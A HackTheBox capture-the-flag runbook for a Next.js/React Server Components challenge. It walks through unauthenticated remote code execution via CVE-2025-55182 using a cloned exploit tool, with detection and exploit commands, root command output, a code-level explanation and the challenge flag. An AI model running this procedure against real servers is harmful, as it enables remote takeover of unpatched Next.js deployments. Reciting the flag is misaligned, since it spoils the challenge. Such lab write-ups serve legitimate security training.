# HTB ReactOOPS :  Runbook

## Challenge Overview
- **Platform**: HackTheBox
- **Category**: Web / RCE
- **Vulnerability**: CVE-2025-55182 / CVE-2025-66478 (React2Shell)
- **Target**: `154.57.164.69:31265` (Next.js 16.0.6 with React 19)
- **Flag**: `HTB{jus7_1n_c4s3_y0u_m1ss3d_r34ct2sh3ll___cr1t1c4l_un4uth3nt1c4t3d_RCE_1n_R34ct___CVE-2025-55182}`

## Prerequisites
- Python 3 / Node.js / git
- Access to the react2shell exploit tool
- Understanding of Next.js RSC and HTTP requests

## Quick Start
```bash
# Clone the exploit tool
git clone https://github.com/freeqaz/react2shell.git
cd react2shell
chmod +x *.sh

# Detect vulnerability
./detect.sh http://154.57.164.69:31265/

# Exploit RCE
./exploit-redirect.sh -q http://154.57.164.69:31265 "cat /app/flag.txt"
```

## Solution Steps

### 1. Enumerate the Target
```bash
curl -v http://154.57.164.69:31265/
```
Look for headers:
- `X-Powered-By: Next.js` :  Next.js framework
- `Vary: rsc` :  React Server Components enabled

### 2. Identify the Vulnerability
Check the Next.js version. Versions 16.0.0 through 16.0.6 are vulnerable to CVE-2025-55182. The fix was released in 16.0.7+.

### 3. Run the Detection Script
```bash
./detect.sh http://154.57.164.69:31265/
```
A vulnerable server returns HTTP 500 with `E{"digest":"..."}` in the response body, confirming the missing `hasOwnProperty` check in the Flight protocol deserialization.

### 4. Execute Commands via RCE
```bash
# Confirm RCE
./exploit-redirect.sh -q http://154.57.164.69:31265 "id"
# Output: uid=0(root) gid=0(root) groups=0(root)...

# Find the flag
./exploit-redirect.sh -q http://154.57.164.69:31265 "ls /app"

# Read the flag
./exploit-redirect.sh -q http://154.57.164.69:31265 "cat /app/flag.txt"
```

### 5. Get the Flag
```
HTB{jus7_1n_c4s3_y0u_m1ss3d_r34ct2sh3ll___cr1t1c4l_un4uth3nt1c4t3d_RCE_1n_R34ct___CVE-2025-55182}
```

## Technical Details

### Vulnerability Explanation
The Flight protocol (used by React Server Components) deserializes client-controlled function references. The vulnerable code in `ReactFlightReplyServer.js`:

```javascript
function getOutlinedModel(response, id) {
    let chunk = chunks.get(id);
    const value = chunk.value;

    if (reference.startsWith('$')) {
        const refId = parseInt(reference.slice(1).split(':')[0]);
        const path = reference.slice(1).split(':').slice(1);

        let obj = chunks.get(refId).value;

        // VULNERABLE: No hasOwnProperty check
        for (let i = 0; i < path.length; i++) {
            obj = obj[path[i]];  // Allows prototype chain traversal
        }
        return obj;
    }
}
```

Without the `hasOwnProperty` check, an attacker can traverse the prototype chain:
- `$1:__proto__:then` → accesses `Chunk.prototype.then`
- `$1:__proto__:constructor` → accesses `Function` constructor
- Then the attacker provides a fake function that gets called when React awaits the response

### Exploitation Flow
1. Craft a multipart POST with `Next-Action: x` header
2. Include a reference like `$1:__proto__:then` that resolves to the `Function.prototype` constructor
3. Provide a payload that invokes the constructor with malicious code
4. React calls the function during serialization, executing it in the server context
5. Arbitrary code runs as root (the Node.js server runs as root)

## Verification Checklist
- [ ] `curl` shows `X-Powered-By: Next.js` and `Vary: rsc`
- [ ] `./detect.sh` returns HTTP 500 with `E{"digest"` pattern
- [ ] `./exploit-redirect.sh -q "id"` returns `uid=0(root)`
- [ ] `./exploit-redirect.sh -q "cat /app/flag.txt"` returns the flag

## Common Pitfalls
| Issue | Solution |
|-------|----------|
| Detection returns 200 | Target may be patched; check Next.js version |
| Exploit returns empty output | Ensure correct URL format (include trailing slash) |
| `git clone` fails | Try HTTPS or check network access |
| chmod errors | Files may not be executable; run `chmod +x *.sh` |

## Files
- Exploit tool: `react2shell/` (cloned from GitHub)
- Working exploit: `exploit.py`
